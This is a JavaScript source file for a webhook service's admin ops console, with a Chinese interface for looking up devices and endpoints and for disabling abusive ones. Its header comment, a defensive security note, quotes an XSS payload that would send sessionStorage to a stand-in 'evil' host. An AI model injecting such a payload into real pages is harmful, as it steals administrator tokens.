"use strict";

/*
 * hookgo ops console.
 *
 * SECURITY INVARIANT — this file contains no innerHTML, insertAdjacentHTML or
 * document.write, and must not grow any.
 *
 * endpoints.label is user-authored free text, device registration is anonymous
 * and unauthenticated, and this page keeps ADMIN_TOKEN in sessionStorage. A
 * label of `<img src=x onerror="fetch('https://evil/'+sessionStorage...)">`
 * would be a full compromise. Every API-derived string enters the DOM through
 * textContent; the CSP in public/_headers is the second layer, not the first.
 */

const TOKEN_KEY = "hookgo_admin_token";
let token = sessionStorage.getItem(TOKEN_KEY) || "";
let lastQuery = "";

// ---------------------------------------------------------------- DOM helpers

const $ = (id) => document.getElementById(id);

function el(tag, text, className) {
	const node = document.createElement(tag);
	if (text !== undefined && text !== null) node.textContent = String(text);
	if (className) node.className = className;
	return node;
}

/** Every table cell in this file goes through here. */
function cell(value, className) {
	const td = el("td", value === null || value === undefined ? "—" : value);
	if (className) td.className = className;
	return td;
}

function clear(node) {
	while (node.firstChild) node.removeChild(node.firstChild);
}

function fillList(dl, pairs) {
	clear(dl);
	for (const [key, value] of pairs) {
		dl.appendChild(el("dt", key));
		dl.appendChild(el("dd", value === null || value === undefined ? "—" : value));
	}
}

function fillRows(table, rows, build) {
	const body = table.tBodies[0] || table.appendChild(document.createElement("tbody"));
	clear(body);
	if (rows.length === 0) {
		const tr = body.insertRow();
		const td = cell("暂无数据", "muted");
		td.colSpan = 8;
		tr.appendChild(td);
		return;
	}
	for (const row of rows) body.appendChild(build(row));
}

function when(ms) {
	if (!ms) return "—";
	return new Date(ms).toLocaleString("sv-SE").replace("T", " ");
}

function ago(ms) {
	if (!ms) return "从未";
	const days = Math.floor((Date.now() - ms) / 86400000);
	if (days === 0) return "今天";
	return days + " 天前";
}

let toastTimer = null;
function toast(message, isError) {
	const node = $("toast");
	node.textContent = message;
	node.className = isError ? "error" : "ok";
	node.hidden = false;
	clearTimeout(toastTimer);
	toastTimer = setTimeout(() => {
		node.hidden = true;
	}, 6000);
}

// ------------------------------------------------------------------- API

async function api(path, init) {
	const options = init || {};
	const headers = Object.assign({}, options.headers, {
		authorization: "Bearer " + token,
	});
	if (options.body) headers["content-type"] = "application/json";

	const response = await fetch(path, Object.assign({}, options, { headers }));

	// 401 is the only status worth special-casing: assertAdmin throws the same
	// UnauthorizedException whether the token is wrong or ADMIN_TOKEN was never
	// set on the Worker, so the message has to cover both.
	if (response.status === 401) {
		lock("token 无效，或服务端未设置 ADMIN_TOKEN");
		throw new Error("unauthorized");
	}

	const body = await response.json().catch(() => null);
	if (!response.ok || !body || body.success !== true) {
		const message =
			(body && body.errors && body.errors[0] && body.errors[0].message) ||
			"HTTP " + response.status;
		throw new Error(message);
	}
	return body.result;
}

// ------------------------------------------------------------------ gate

function lock(message) {
	token = "";
	sessionStorage.removeItem(TOKEN_KEY);
	$("app").hidden = true;
	$("tabs").hidden = true;
	$("lock-btn").hidden = true;
	$("gate").hidden = false;
	const error = $("gate-error");
	if (message) {
		error.textContent = message;
		error.hidden = false;
	} else {
		error.hidden = true;
	}
}

async function unlock(candidate) {
	token = candidate;
	try {
		const overview = await api("/v1/admin/overview");
		sessionStorage.setItem(TOKEN_KEY, candidate);
		$("gate").hidden = true;
		$("gate-error").hidden = true;
		$("app").hidden = false;
		$("tabs").hidden = false;
		$("lock-btn").hidden = false;
		renderOverview(overview);
		$("q").focus();
	} catch (err) {
		if (err.message !== "unauthorized") lock(err.message);
	}
}

// ---------------------------------------------------------------- triage

async function runLookup(raw) {
	const q = (raw !== undefined ? raw : $("q").value).trim();
	if (!q) return;
	lastQuery = q;

	let result;
	try {
		result = await api("/v1/admin/lookup?q=" + encodeURIComponent(q));
	} catch (err) {
		if (err.message !== "unauthorized") toast(err.message, true);
		return;
	}

	const empty = $("triage-empty");
	if (!result.device) {
		$("triage-result").hidden = true;
		empty.textContent = "没有匹配：" + result.query + "（kind=" + result.kind + "）";
		empty.hidden = false;
		return;
	}
	empty.hidden = true;
	$("triage-result").hidden = false;

	renderEndpoint(result);
	renderDevice(result);
	renderSiblings(result);
}

function renderEndpoint(result) {
	const facts = $("endpoint-facts");
	const actions = $("endpoint-actions");
	clear(actions);

	const e = result.endpoint;
	if (!e) {
		fillList(facts, [["查询类型", result.kind + "（直接查的设备，无单个 endpoint）"]]);
		return;
	}

	fillList(facts, [
		["slug", e.slug],
		["URL", e.url],
		["label", e.label],
		["状态", e.enabled ? "启用" : "已禁用（" + (e.disabled_reason || "?") + "）"],
		["创建于", when(e.created_at)],
		["最后请求", when(e.last_request_at) + "（" + ago(e.last_request_at) + "）"],
		["累计请求", e.request_count],
	]);

	const copy = el("button", "复制 URL");
	copy.type = "button";
	copy.addEventListener("click", () => {
		navigator.clipboard.writeText(e.url).then(
			() => toast("已复制"),
			() => toast("复制失败", true),
		);
	});
	actions.appendChild(copy);
	actions.appendChild(actionButton(e));
}

function renderDevice(result) {
	const d = result.device;
	fillList($("device-facts"), [
		["id", d.id],
		["plan", d.plan],
		["在线", result.connected ? "是" : "否"],
		["平台", d.platform],
		["App 版本", d.app_version],
		["注册于", when(d.created_at)],
		["最后活跃", when(d.last_seen_at)],
		["设备状态", d.disabled_at ? "已禁用（" + (d.disabled_reason || "?") + "）" : "正常"],
	]);

	fillRows($("usage-table"), result.usage, (row) => {
		const tr = document.createElement("tr");
		tr.appendChild(cell(row.period));
		tr.appendChild(cell(row.webhooks, "num"));
		return tr;
	});
}

function renderSiblings(result) {
	const rows = result.sibling_endpoints || [];
	$("sibling-count").textContent = "（" + rows.length + "）";

	fillRows($("siblings"), rows, (row) => {
		const tr = document.createElement("tr");
		if (result.endpoint && row.slug === result.endpoint.slug) tr.className = "focus";
		tr.appendChild(cell(row.slug));
		tr.appendChild(cell(row.label));
		tr.appendChild(
			cell(row.enabled ? "启用" : "已禁用（" + (row.disabled_reason || "?") + "）"),
		);
		tr.appendChild(cell(row.request_count, "num"));
		tr.appendChild(cell(ago(row.last_request_at)));
		const action = document.createElement("td");
		action.appendChild(actionButton(row));
		tr.appendChild(action);
		return tr;
	});

	const enabled = rows.filter((r) => r.enabled);
	const batch = $("disable-all-btn");
	batch.textContent = "禁用该设备全部 " + enabled.length + " 个启用中的 endpoint";
	batch.disabled = enabled.length === 0;
}

function actionButton(endpoint) {
	const disable = endpoint.enabled;
	const button = el("button", disable ? "禁用 (abuse)" : "恢复", disable ? "danger" : "");
	button.type = "button";
	button.addEventListener("click", async () => {
		if (disable && !confirm("禁用 " + endpoint.slug + "？\n该 endpoint 会立即返回 403。")) {
			return;
		}
		try {
			await mutate(endpoint.slug, disable);
			toast(
				(disable ? "已禁用 " : "已恢复 ") +
					endpoint.slug +
					" · " +
					new Date().toLocaleTimeString("sv-SE") +
					" · 边缘缓存已失效，秒级生效",
			);
			// Re-run the lookup rather than patching local state, so the page
			// always shows what D1 actually says.
			await runLookup(lastQuery);
		} catch (err) {
			if (err.message !== "unauthorized") toast(err.message, true);
		}
	});
	return button;
}

function mutate(slug, disable) {
	const path = "/v1/admin/endpoints/" + encodeURIComponent(slug) + (disable ? "/disable" : "/enable");
	return api(path, {
		method: "POST",
		body: disable ? JSON.stringify({ reason: "abuse" }) : undefined,
	});
}

async function disableAll() {
	// Re-read rather than trusting what is on screen: the table may have been
	// rendered minutes ago, and this is the one action that touches everything.
	let result;
	try {
		result = await api("/v1/admin/lookup?q=" + encodeURIComponent(lastQuery));
	} catch (err) {
		if (err.message !== "unauthorized") toast(err.message, true);
		return;
	}

	const targets = (result.sibling_endpoints || []).filter((r) => r.enabled);
	if (targets.length === 0) return;
	if (!confirm("禁用该设备的全部 " + targets.length + " 个 endpoint？")) return;

	const log = $("batch-log");
	log.hidden = false;
	log.textContent = "";

	// Sequential, not Promise.all: a partial failure has to be visible, and the
	// operator needs to know exactly where it stopped.
	let done = 0;
	for (const target of targets) {
		try {
			await mutate(target.slug, true);
			done += 1;
			log.textContent = "已禁用 " + done + " / " + targets.length;
		} catch (err) {
			log.textContent =
				"在 " + target.slug + " 处停止：" + err.message + "（已完成 " + done + " / " + targets.length + "）";
			if (err.message !== "unauthorized") toast("批量禁用中断", true);
			await runLookup(lastQuery);
			return;
		}
	}
	toast("已禁用全部 " + done + " 个");
	await runLookup(lastQuery);
}

// --------------------------------------------------------------- overview

function scalarCard(title, entries, note) {
	const card = el("article", null, "card");
	card.appendChild(el("h2", title));
	const dl = document.createElement("dl");
	fillList(dl, entries);
	card.appendChild(dl);
	if (note) card.appendChild(el("p", note, "muted small"));
	return card;
}

function renderOverview(data) {
	$("overview-stamp").textContent =
		"生成于 " +
		when(data.generated_at) +
		" · 当前周期 " +
		data.period +
		" · 计数最多滞后 " +
		data.caveats.staleness_seconds +
		" 秒（DO alarm 刷盘）";

	const d = data.devices || {};
	const e = data.endpoints || {};

	const scalars = $("scalars");
	clear(scalars);
	scalars.appendChild(
		scalarCard("设备", [
			["总数", d.devices],
			["free / beta / pro", (d.free || 0) + " / " + (d.beta || 0) + " / " + (d.pro || 0)],
			["已禁用", d.disabled],
			["7 日活跃", d.active_7d],
			["7 日新增", d.new_7d],
			["30 日新增", d.new_30d],
		]),
	);
	scalars.appendChild(
		scalarCard(
			"Endpoint",
			[
				["总数", e.endpoints],
				["启用中", e.enabled],
				["30 天回收", e.reclaimed],
				["滥用禁用", e.abuse],
				["用户禁用", e.user_disabled],
				["从未被请求", e.never_used],
			],
			"「从未被请求」是 §21 六十秒首次体验是否成立的直接测量。它上涨是产品事故，不是运维事故。",
		),
	);

	fillRows($("signups"), data.signups_by_month, (row) => {
		const tr = document.createElement("tr");
		tr.appendChild(cell(row.period));
		tr.appendChild(cell(row.devices, "num"));
		return tr;
	});

	fillRows($("relay"), data.relay_by_month, (row) => {
		const tr = document.createElement("tr");
		tr.appendChild(cell(row.period));
		tr.appendChild(cell(row.webhooks, "num"));
		tr.appendChild(cell(row.devices, "num"));
		return tr;
	});

	$("heavy-note").textContent =
		"PRD §23.3 的口径是「单个 endpoint 月请求量 > " +
		data.heavy_threshold +
		"」，但 endpoints.request_count 是累计值、usage_months 只到 device 粒度，" +
		"两者都给不出 endpoint 的月度量。所以这里按【设备】统计。" +
		"点「查看」下钻可以看到该设备每个 endpoint 的累计请求数——累计不等于本月。";

	fillRows($("heavy"), data.heavy_devices, (row) => {
		const tr = document.createElement("tr");
		tr.appendChild(cell(row.device_id));
		tr.appendChild(cell(row.plan));
		tr.appendChild(cell(row.webhooks, "num"));
		tr.appendChild(cell(row.endpoint_count, "num"));
		tr.appendChild(cell(ago(row.last_seen_at)));
		const action = document.createElement("td");
		const view = el("button", "查看");
		view.type = "button";
		view.addEventListener("click", () => {
			showPanel("triage");
			$("q").value = row.device_id;
			runLookup(row.device_id);
		});
		action.appendChild(view);
		tr.appendChild(action);
		return tr;
	});
}

// ------------------------------------------------------------------- tabs

function showPanel(name) {
	for (const tab of document.querySelectorAll("#tabs .tab")) {
		tab.classList.toggle("active", tab.dataset.panel === name);
	}
	$("panel-triage").hidden = name !== "triage";
	$("panel-overview").hidden = name !== "overview";
}

// ------------------------------------------------------------------- wiring

$("unlock-btn").addEventListener("click", () => unlock($("token").value.trim()));
$("token").addEventListener("keydown", (event) => {
	if (event.key === "Enter") unlock($("token").value.trim());
});
$("lock-btn").addEventListener("click", () => lock(null));

$("lookup-btn").addEventListener("click", () => runLookup());
$("q").addEventListener("keydown", (event) => {
	if (event.key === "Enter") runLookup();
});
$("disable-all-btn").addEventListener("click", disableAll);

for (const tab of document.querySelectorAll("#tabs .tab")) {
	tab.addEventListener("click", async () => {
		showPanel(tab.dataset.panel);
		const source = {
			overview: ["/v1/admin/overview", renderOverview],
		}[tab.dataset.panel];
		if (!source) return;
		try {
			source[1](await api(source[0]));
		} catch (err) {
			if (err.message !== "unauthorized") toast(err.message, true);
		}
	});
}

// A token already in sessionStorage is probed silently on load.
if (token) unlock(token);
